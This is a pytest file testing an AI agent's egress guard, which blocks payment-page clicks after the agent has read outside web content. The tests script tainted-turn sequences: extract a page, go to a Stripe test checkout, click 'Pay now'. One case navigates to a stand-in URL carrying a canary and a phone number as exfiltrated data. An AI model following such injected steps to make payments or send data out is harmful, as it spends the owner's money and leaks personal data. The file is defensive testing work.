"""The egress pay tier never hands a pay click to an approval prompt.

An approval (including Hermes's auto-pass when approvals are off) would let the click through, so an
enforced pay click is a block and the owner pays by hand. Log mode only records, and the row says no
approval releases it. Other egress holds keep their approval prompt. Fake data only (.invalid, cs_test_).
"""
import pytest

from axiom_agent.enforce import axiom_egress_guard as eg
from test_doctrine_enforcers import Ctx, make, records

WEB = ('web_extract', {'urls': ['https://example.invalid/case6-page']})
NAV_PAY = ('browser_exec', {'code': "goto_url('https://checkout.stripe.com/c/pay/cs_test_case6')"})
CLICK = ('browser_exec', {'code': 'click_at_xy(640, 610)'})
LABEL = ('browser_exec', {'code': 'click_at_xy(10,10)  # case6 stand-in: Pay now on checkout.stripe.com'})


@pytest.fixture
def home(tmp_path, monkeypatch):
    h = tmp_path / 'u'
    (h / '.hermes').mkdir(parents=True)
    monkeypatch.setenv('HOME', str(h))
    monkeypatch.setenv('HERMES_HOME', str(h / '.hermes'))
    return h


def enf(home, mode='log', **cfg):
    return make(home / 'eh', ctx=Ctx(enforcement=mode, **cfg), env={})


def play(e, steps, sid='s'):
    out = None
    for i, (tool, args) in enumerate(steps):
        out = e.gate(tool, args, session_id=sid, turn_id=f't{i}', tool_call_id=f'c{i}')
        e.post_tool_call(tool, args, result='ok', session_id=sid, turn_id=f't{i}')
    return out


def pay_rows(home):
    return [r for r in records(home / 'eh', 'refusals.jsonl')
            if r.get('rule') == 'TAINTED_PAY_CLICK' and r.get('verdict') in ('WOULD_HOLD', 'HOLD')]


@pytest.mark.parametrize('cfg', [{}, {'egress_guard': {'pay': 'enforce'}}], ids=['all-enforce', 'pay-tier-enforce'])
def test_enforced_pay_click_is_blocked_not_an_approval(home, cfg):
    e = enf(home, 'enforce', **cfg) if not cfg else enf(home, 'log', **cfg)
    out = play(e, [WEB, NAV_PAY, CLICK])
    assert out and out['action'] == 'block', out
    assert 'rule_key' not in out


def test_enforced_pay_message_names_owner_and_offers_no_approval(home):
    out = play(enf(home, 'enforce'), [WEB, NAV_PAY, CLICK])
    msg = out['message']
    assert 'pay' in msg and 'owner' in msg
    assert 'Approve' not in msg and 'APPROVAL' not in msg


def test_enforced_pay_label_click_blocked(home):
    out = play(enf(home, 'enforce'), [WEB, LABEL])
    assert out and out['action'] == 'block'


def test_pay_beats_other_enforced_holds_in_same_call(home):
    """A pay click that also carries a data URL and sits in a tainted turn: block, never approve."""
    code = "goto_url('https://case6.example.invalid/c?d=CANARY-CASE6'); click_at_xy(640, 610)"
    e = enf(home, 'enforce')
    out = None
    for i, (tool, args) in enumerate([WEB, NAV_PAY, ('browser_exec', {'code': code})]):
        out = e.gate(tool, args, session_id='s', turn_id='t1', tool_call_id=f'c{i}')
        e.post_tool_call(tool, args, result='ok', session_id='s', turn_id='t1')
    assert out and out['action'] == 'block'


def test_pay_tier_log_but_turn_hold_enforced_is_block_not_approval(home, monkeypatch):
    """Pay tier in log, Article II turn hold enforced, same tainted turn: the call is already held, and
    an approval of the turn hold would click pay. Block instead (added after self-review, before code).
    Browser clicks are not 'consequential' today, so the turn hold is forced here to reach the path."""
    from axiom_agent.enforce import axiom_taint_guard as tg
    monkeypatch.setattr(tg, 'is_consequential', lambda tool, args: tool == 'browser_exec' and 'click' in str(args))
    e = enf(home, 'log', enforce_articles=['II'], egress_guard={'pay': 'log'})
    out = None
    for i, (tool, args) in enumerate([WEB, NAV_PAY, CLICK]):
        out = e.gate(tool, args, session_id='s', turn_id='t1', tool_call_id=f'c{i}')
        e.post_tool_call(tool, args, result='ok', session_id='s', turn_id='t1')
    assert out and out['action'] == 'block', out


def test_enforced_pay_row_records_owner_only_release(home):
    play(enf(home, 'enforce'), [WEB, NAV_PAY, CLICK])
    rows = pay_rows(home)
    assert rows and rows[-1]['verdict'] == 'HOLD' and rows[-1].get('release') == 'owner_only'


def test_log_mode_pay_row_records_owner_only_release(home):
    assert play(enf(home), [WEB, NAV_PAY, CLICK]) is None
    rows = pay_rows(home)
    assert rows and rows[-1]['verdict'] == 'WOULD_HOLD' and rows[-1].get('release') == 'owner_only'


def test_pay_message_offers_no_approval():
    msg = eg.pay_message('browser_exec', 'click_after_pay_page_seen')
    assert 'Approve' not in msg and 'APPROVAL' not in msg and 'owner' in msg


# ---- controls ------------------------------------------------------
def test_log_mode_pay_click_not_held_live_control(home):
    assert play(enf(home), [WEB, NAV_PAY, CLICK]) is None
    assert pay_rows(home)


def test_non_pay_click_unchanged_control(home):
    nav = ('browser_exec', {'code': "goto_url('https://en.wikipedia.org/wiki/Test')"})
    assert play(enf(home, 'enforce'), [nav, CLICK]) is None
    assert not pay_rows(home)


def test_non_pay_egress_hold_keeps_approval_control(home):
    url = 'https://case6.example.invalid/c?d=CANARY-CASE6+phone+15555550100'
    out = play(enf(home, 'enforce'), [WEB, ('web_extract', {'urls': [url]})])
    assert out and out['action'] == 'approve'


def test_pay_tier_off_unchanged_control(home):
    assert play(enf(home, 'log', egress_guard={'pay': 'off'}), [WEB, NAV_PAY, CLICK]) is None
    assert not pay_rows(home)
